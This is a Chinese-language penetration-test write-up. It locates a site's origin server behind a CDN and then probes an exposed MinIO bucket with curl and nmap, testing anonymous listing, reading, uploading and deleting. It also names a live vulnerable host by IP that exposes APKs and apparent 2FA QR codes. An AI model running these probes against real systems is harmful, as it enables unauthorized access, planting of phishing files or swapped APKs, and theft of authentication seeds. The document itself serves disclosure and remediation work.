# CDN 溯源 → 源站 MinIO 匿名桶（可读；部分实例可写入品牌静态域）

## 一、结论

主站 `https://www.<主域>/` 挂在 CDN 后，真实源站为 `<ORIGIN_IP>`。该主机 **9000 端口** 直接暴露 MinIO S3 API，
桶 `<bucket>`（本例 `nb-image`）的桶策略对**匿名主体**同时放开了：

| 层 | 请求 | 结果 |
|---|---|---|
| ListBucket | `GET /<bucket>?list-type=2&max-keys=1000` | `200` + `<ListBucketResult>`，`KeyCount=228`，`Server: MinIO` |
| GetObject | `GET /<bucket>/<key>` | `200` + 原文件字节 |
| PutObject | `PUT /<bucket>/<key>`（任意 Content-Length/类型） | `200` + `ETag` |
| DeleteObject | `DELETE /<bucket>/<key>` | `204 No Content`，随后 `GET` → `404` |

该桶同时是站点配置 `qrCodeAddress` 引用的图片存储，并经 nginx 以 `/<bucket>/` 前缀对外提供在品牌静态域上：

```
https://www.<静态域>/<bucket>/website/site-url/<hash>.jpg
```

⇒ 匿名验证者可**在品牌静态域上投放任意文件**（伪造下载页、替换二维码图片、替换业务 APK），
并可**删除既有文件**（数据篡改 / 完整性破坏）。从"读"升级为"写+删"，故定 high 而非 medium。

**但请注意第十一节**：同一 `nb-image` 命名空间在别的主机上可能**只开读**。写面/删面必须逐实例实测，不能跨实例套用。

## 二、前置条件

1. 主站必须在 CDN / WAF 后（本站即为），且存在静态资源前缀（`/<bucket>/`、`/media/`、`/static/`、`/upload/`）。
2. 能拿到候选源站 IP（历史 DNS、证书透传、子域、CDN 回源配置泄露、扫描同 ASN 等）。
3. 源站 `9000`（或 `19000`、`8009`、`9009` 等任意自定义端口）公网可达。
4. **必须直连**：`curl --noproxy '*'`（python `Session().trust_env=False`）。走代理是本类最高频假阴性来源。

## 三、Step 1：溯源定位真实源站（判据是 ETag / body md5 与 CDN 一致）

```bash
D=www.<主域>
IP=<候选源站IP>

# ① 直连 IP + 钉 Host，取状态/大小/ETag
curl -sS --noproxy '*' -m 20 -o /dev/null -D - -H "Host: $D" "http://$IP/" \
  | egrep -i '^(HTTP/|etag|content-length|server)'

# ② 走 CDN 的同一请求，作为对照
curl -sS --noproxy '*' -m 20 -o /dev/null -D - "https://$D/" \
  | egrep -i '^(HTTP/|etag|content-length|server)'

# ③ 强判据：比 ETag（CDN 常原样透传源站 ETag，形如 "6af4480f-5f3d"）与 body md5
curl -sS --noproxy '*' -H "Host: $D" "http://$IP/" | md5sum
curl -sS --noproxy '*'            "https://$D/"  | md5sum
```

命中：ETag 与 `Content-Length` 完全一致（本例 `200 / 24381B / ETag "6af4480f-5f3d"`），
或 body md5 一致 ⇒ `<ORIGIN_IP>` 为真实源站。

**二次确认（可选）**：找一个匿名可调的 API（首页 ajax），直连 IP 带上 Host 调用，
比对返回的业务标识（本例返回 `projectName=GoPay`）与 CDN 侧 md5 一致，即可排除"同款 404 页"。

## 四、Step 2：探 API 端口与桶匿名读

```bash
B=<bucket>            # 本例 nb-image
S=http://$IP:9000

# 端点性质
curl -sS --noproxy '*' -m 20 -D - -o /dev/null "$S/" | head -20
#   本例 200 + Server: MinIO（非 307 说明未强制跳控制台）

# 主判据：匿名列举（判 XML，不只看状态码）
curl -sS --noproxy '*' -m 30 -o list.xml \
  -w 'http=%{http_code} size=%{size_download} ct=%{content_type}\n' \
  "$S/$B?list-type=2&max-keys=1000"
head -c 400 list.xml
#   命中：200 / application/xml / <ListBucketResult><Name>nb-image</Name><KeyCount>228</KeyCount>...
#   未命中：403 + <Error><Code>AccessDenied</Code> ⇒ 该桶匿名不可列，换桶/换端口

# 顶层结构
curl -sS --noproxy '*' "$S/$B?list-type=2&delimiter=/" | grep -o '<Prefix>[^<]*</Prefix>'
```

端口不固定：MinIO 部署常见 `9000`/`19000`，但也有排在 `8009`、`9009` 等自定义端口的实例（见第十一节）。
先 `nmap -n -Pn -p- --min-rate 2000 <IP>`，再把每个 200 + `Server: MinIO` 的端口都跑一遍列举。

**path-style vs vhost-style**：本类实例基本是 path-style（`/<bucket>/`）；vhost 风格
（`http://<bucket>.<IP>:<port>/`）常解析不到，别因为 vhost 失败就判定桶不存在。

## 五、Step 3：写面（必须单独验证，与读面独立）

```bash
P="_probe_$(date +%s).txt"
printf 'probe-%s' "$RANDOM" > /tmp/p.txt

# 匿名 PUT
curl -sS --noproxy '*' -m 20 -X PUT -D - --data-binary @/tmp/p.txt \
  "$S/$B/$P"
#   命中：HTTP/1.1 200 OK / ETag: "a401f6102e491c3d50ebb202f8a1aee4"
#   未命中：403 SignatureDoesNotMatch / AccessDenied ⇒ 写面关闭（很常见，见第十一节）

# 回读（同端口）
curl -sS --noproxy '*' -m 20 "$S/$B/$P"
#   命中：200 + 正文即探针内容

# 通过品牌静态域取（证明对外可访问 = 可在品牌域投毒）
curl -sS --noproxy '*' -m 20 -D - "https://www.<静态域>/$B/$P" | head -5
```

**注意**：只 PUT 唯一前缀的无害探针，不做任何业务覆盖。

## 六、Step 4：删面（用自己写的探针验证，验完立即删）

```bash
curl -sS --noproxy '*' -m 20 -X DELETE -D - "$S/$B/$P"
#   命中：HTTP/1.1 204 No Content
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$S/$B/$P"
#   命中：404 ⇒ 匿名删除成立（数据完整性风险）
```

## 七、判据表

| 观测 | 含义 |
|---|---|
| 直连 IP + Host 的 ETag / body md5 与 CDN 响应逐字一致 | **真实源站确认**（主判据） |
| `<port>` 根路径 `200` + `Server: MinIO` | MinIO API 直暴露 |
| `GET ?list-type=2` → `200` + `application/xml` + `<ListBucketResult>` + `<Name>` 等于桶名 | 桶级匿名列举成立 |
| `PUT` → `200` + `ETag` 且随后 `GET` 回读到自己的字节 | **匿名写成立**（关键升级点） |
| 静态域 `/<bucket>/<key>` 也能 200 | 写入物已进入品牌对外分发域 |
| `DELETE` → `204` 且再 `GET` → `404` | **匿名删成立**（完整性风险） |
| 随机桶 `403 AccessDenied` / 随机 Key `404` | 排除 catch-all，确认是真实权限 |
| `200` 但正文是 HTML/SPA | 反代回落，**假阳性** |
| `403 SignatureDoesNotMatch` | 该操作要求签名，写面关闭 |

## 八、失败时的常见原因

1. **一切请求都 403/502/000** → 没绕代理。检查 `--noproxy '*'`、`HTTP(S)_PROXY`/`ALL_PROXY`、`requests trust_env=False`。
2. **直连 IP 返回 200 但内容与 CDN 无关** → `Host` 没钉对，或该 IP 是共享 IP 上的默认站。换 Host、加 HTTPS+SNI（`--resolve`）。
3. **CDN 走 HTTPS、源站只开 80/443 反代** → 9000 被防火墙封。改试源站的 `http://<IP>/<bucket>/?list-type=2`（nginx 前缀剥离），或换 `19000`/`8009`。
4. **列得出但读不出** → ListBucket 与 GetObject 是独立授权；用列举拿 Key 直取再判。
5. **读得出但 PUT 403** → 常见，多数桶只放开读。**不要因为读成功就假定写成功**，反之亦然。
6. **PUT 200 但静态域 404** → 静态域走的是不同 bucket 或不同前缀，检查站点配置（如 `qrCodeAddress`、前端 bundle 里的 bucket 常量）确认映射关系。
7. **PUT 报 `XMinioInvalidObjectName`** → Key 命名非法（以 `/` 结尾、含控制字符）；用简单 ASCII 名。
8. **翻页 400** → `continuation-token` 必须 URL 编码且每页重取。

## 九、影响与修复

- 影响：品牌静态域任意文件投放（钓鱼/篡改/替换 APK）+ 既有文件删除，用户端无感，CDN 缓存还会放大分发；只读实例则是业务图片、APK 与 Google 验证器绑定二维码（TOTP 种子面）成批泄露。
- 修复：桶策略去掉匿名 `s3:PutObject` / `s3:DeleteObject` / `s3:ListBucket`；只对固定前缀放开 `GetObject`；
  API 端口仅内网/安全组放行；前端只读走预签名或专用只读账号；开启桶访问日志监控匿名写删。

## 十、验证边界（如实记录）

- 写入仅一个 29 字节唯一前缀探针，验证完已 DELETE 清除；未覆盖/未删除任何业务对象。
- 列举打到 `max-keys=1000` 单页返回 228 个对象（含站点图片与业务 APK 名），未批量下载。
- 仅证明权限边界，未利用写面做持久化或投毒。
- 第十一节的 :8009 实例全程只读 GET，未做任何 PUT/DELETE。

## 十一、同一 nb-image 命名空间的另一个实例：:8009 匿名只读（多实例权限面必须逐台实测）

2026-11-19（finding 675 / task#39）在另一台旁路主机 `34.96.162.216` 的 **8009** 端口发现同名桶 `nb-image`
对匿名主体开放 **仅 ListBucket + GetObject**，其余桶与 ListBuckets 全部拒绝：

| 请求（Host: 34.96.162.216:8009） | 结果 |
|---|---|
| `GET /nb-image/?list-type=2&max-keys=1000` | `200` + `application/xml`，`<ListBucketResult>` 共 **98** 个 `<Contents>` |
| `GET /nb-image/<key>` | `200` + 原文件字节 |
| `GET /website/?list-type=2` | `403` `<Code>AccessDenied</Code>` |
| `GET /`（ListBuckets） | `403` |

暴露形态与实例 A 完全同源同款：

- `website/google-pin/<ts><hash>.jpeg`（13 张，2267B 级，实际 300x300 PNG 却用 .jpeg 扩展名）——疑似 Google Authenticator 绑定二维码，即 **TOTP 种子面**；
- `dev-image/website/site-url/<hash>.png`（70B 级）——收款二维码；
- `website/document/*.apk`（最大 63MB 级）——业务 APK。

复现命令：

```bash
P=http://34.96.162.216:8009
B=nb-image

# ① 匿名列举 + XML 解析计数
curl -sS --noproxy '*' -m 20 -D - -o list.xml "$P/$B/?list-type=2&max-keys=1000"
python3 - <<'PY'
import xml.etree.ElementTree as ET
r = ET.parse('list.xml').getroot()
keys = [c.find('{*}Key').text for c in r.findall('{*}Contents')]
print(len(keys), keys[:3])
PY

# ② 单对象直取
curl -sS --noproxy '*' -o obj.bin -w '%{http_code} %{size_download} %{content_type}\n' "$P/$B/<key>"

# ③ 阴性对照（必须做）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$P/website/?list-type=2"   # 期望 403
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$P/"                       # 期望 403
```

判据与结论：

- `200` + `<ListBucketResult><Name>nb-image</Name>` 且 `Contents` 数 > 0 ⇒ 该主机该桶匿名可列成立；只读即可定为数据泄露（medium）。
- **同一命名空间 ≠ 同一实例**：实例 A（:9000）写删全开 → critical；实例 B（:8009）只读 → medium。
  不要用 A 的结论替 B 下影响判断，每台主机都要单独验 List / Get / Put / Delete 四层。
- 其它桶 403 + 根路径 ListBuckets 403 ⇒ 排除“MinIO 整体匿名”误判。
- 只列不下载即足以定性；即便下载到 2FA 绑定二维码，也严禁尝试导入/绑定（越界且无必要）。

失败时的常见原因（本实例特有）：

1. 用 vhost 风格 `http://nb-image.34.96.162.216:8009/` 访问失败 → 该实例是 path-style，改 `/<bucket>/`。
2. 只扫 9000 会漏：8009 这类自定义端口要 `nmap -p-` 才看得见。
3. 其它桶 403 时不要误判为“整站无漏洞”，单桶开放就已成立。